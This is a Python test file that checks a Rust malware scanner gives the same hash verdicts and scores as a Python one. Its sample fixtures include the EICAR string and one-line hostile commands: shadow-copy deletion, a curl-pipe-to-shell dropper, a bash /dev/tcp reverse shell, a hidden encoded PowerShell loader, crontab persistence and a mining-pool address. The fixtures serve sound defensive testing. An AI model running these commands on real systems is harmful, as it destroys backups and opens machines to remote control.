"""The Rust `wg scan` must give the same hash verdicts as the Python scanner.

Skipped if the Rust binary is not built (cd rust && cargo build --release).
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
EXE = "wg.exe" if sys.platform == "win32" else "wg"
CANDIDATES = [ROOT / "rust" / "target" / "release" / EXE, ROOT / "rust" / "target" / "debug" / EXE]
WG = next((p for p in CANDIDATES if p.exists()), None)
pytestmark = pytest.mark.skipif(WG is None, reason="Rust wg binary not built")

EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*").encode()


def _run(cmd: list[str], home: Path) -> tuple[int, list[dict]]:
    env = dict(os.environ, WAREGONE_HOME=str(home))
    r = subprocess.run(cmd, capture_output=True, text=True, env=env, timeout=120)
    return r.returncode, json.loads(r.stdout or "[]")


def test_same_hash_verdicts_as_python(tmp_path):
    home = tmp_path / "home"
    (home / "signatures").mkdir(parents=True)
    data = tmp_path / "data"
    (data / "sub").mkdir(parents=True)
    (data / "eicar.com").write_bytes(EICAR)
    (data / "sub" / "listed.bin").write_bytes(b"listed by the user")
    (data / "sub" / "driver.sys").write_bytes(b"a vulnerable driver")
    for i in range(20):
        (data / f"clean{i}.txt").write_text(f"clean file {i}\n")
    import hashlib
    h = lambda b: hashlib.sha256(b).hexdigest()  # noqa: E731
    (home / "signatures" / "hashes.txt").write_text(f"{h(b'listed by the user')} Parity-Family\n")
    (home / "signatures" / "vulnerable_drivers.txt").write_text(
        f"{h(b'a vulnerable driver')} vulnerable: Parity.sys\n")

    rc_rs, rs = _run([str(WG), "scan", str(data), "--json", "--all"], home)
    rc_py, py = _run([sys.executable, "-m", "waregone", "scan", str(data), "--json", "--all"], home)
    assert rc_rs == rc_py == 1

    def by_path(items):
        return {Path(f["path"]).relative_to(data).as_posix(): f for f in items}

    rs_map, py_map = by_path(rs), by_path(py)
    assert rs_map.keys() == py_map.keys()
    for name in rs_map:
        assert rs_map[name]["sha256"] == py_map[name]["sha256"], name
        rs_hash_reasons = [r for r in rs_map[name]["reasons"] if r.startswith(("Known-bad hash", "LOLDrivers"))]
        py_hash_reasons = [r for r in py_map[name]["reasons"] if r.startswith(("Known-bad hash", "LOLDrivers"))]
        assert rs_hash_reasons == py_hash_reasons, name
    # Python also has YARA and heuristics, so it can only score higher, never lower.
    for name in rs_map:
        assert py_map[name]["score"] >= rs_map[name]["score"], name


SAMPLES = {
    # name: content. Kinds: script, text, source, binary. No PE/ELF/ZIP/OLE (Python-only deep analysis).
    "wipe.bat": b"vssadmin delete shadows /all /quiet\r\nwbadmin delete catalog -quiet\r\n",
    "dropper.sh": b"#!/bin/sh\ncurl -s http://example.invalid/x | sh\nchmod +x /tmp/x\nhistory -c\n",
    "rev": b"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n",
    "loader.ps1": b"powershell -nop -w hidden -enc SQBFAFgA\nIEX (New-Object Net.WebClient)\n",
    "README.md": b"Ransomware runs vssadmin delete shadows; see /dev/tcp/ and stratum+tcp:// examples.\n",
    "note.txt": b"Your files have been encrypted! Send bitcoin to decrypt them.\n",
    "notes.md": b"your files have been encrypted, pay bitcoin to decrypt\n",
    "invoice.pdf.exe": b"plain text that is not a program\n",
    "miner.conf": b"pool = stratum+tcp://pool.example.invalid:3333\n",
    "cron.txt": b"echo '* * * * * /tmp/x' | crontab -\nsystemctl enable evil\n",
    "blob.bin": bytes(range(256)) * 4,
    "clean.py": b"print('hello')\n",
    "eicar.com": EICAR,
}


def test_same_scores_for_scripts_text_and_yara(tmp_path):
    home = tmp_path / "home"
    home.mkdir()
    data = tmp_path / "samples"
    data.mkdir()
    for name, body in SAMPLES.items():
        (data / name).write_bytes(body)
    rc_rs, rs = _run([str(WG), "scan", str(data), "--json", "--all", "-j", "4"], home)
    rc_py, py = _run([sys.executable, "-m", "waregone", "scan", str(data), "--json", "--all"], home)
    assert rc_rs == rc_py == 1
    rs_map = {Path(f["path"]).name: f for f in rs}
    py_map = {Path(f["path"]).name: f for f in py}
    assert rs_map.keys() == py_map.keys() == SAMPLES.keys()
    for name in SAMPLES:
        r, p = rs_map[name], py_map[name]
        assert r["details"]["kind"] == p["details"]["kind"], name
        assert r["score"] == p["score"], (name, r["reasons"], p["reasons"])
        assert r["verdict"] == p["verdict"], name
        assert sorted(r["reasons"]) == sorted(p["reasons"]), name
        assert sorted(r["engine_hits"].get("yara", [])) == sorted(p["engine_hits"].get("yara", [])), name
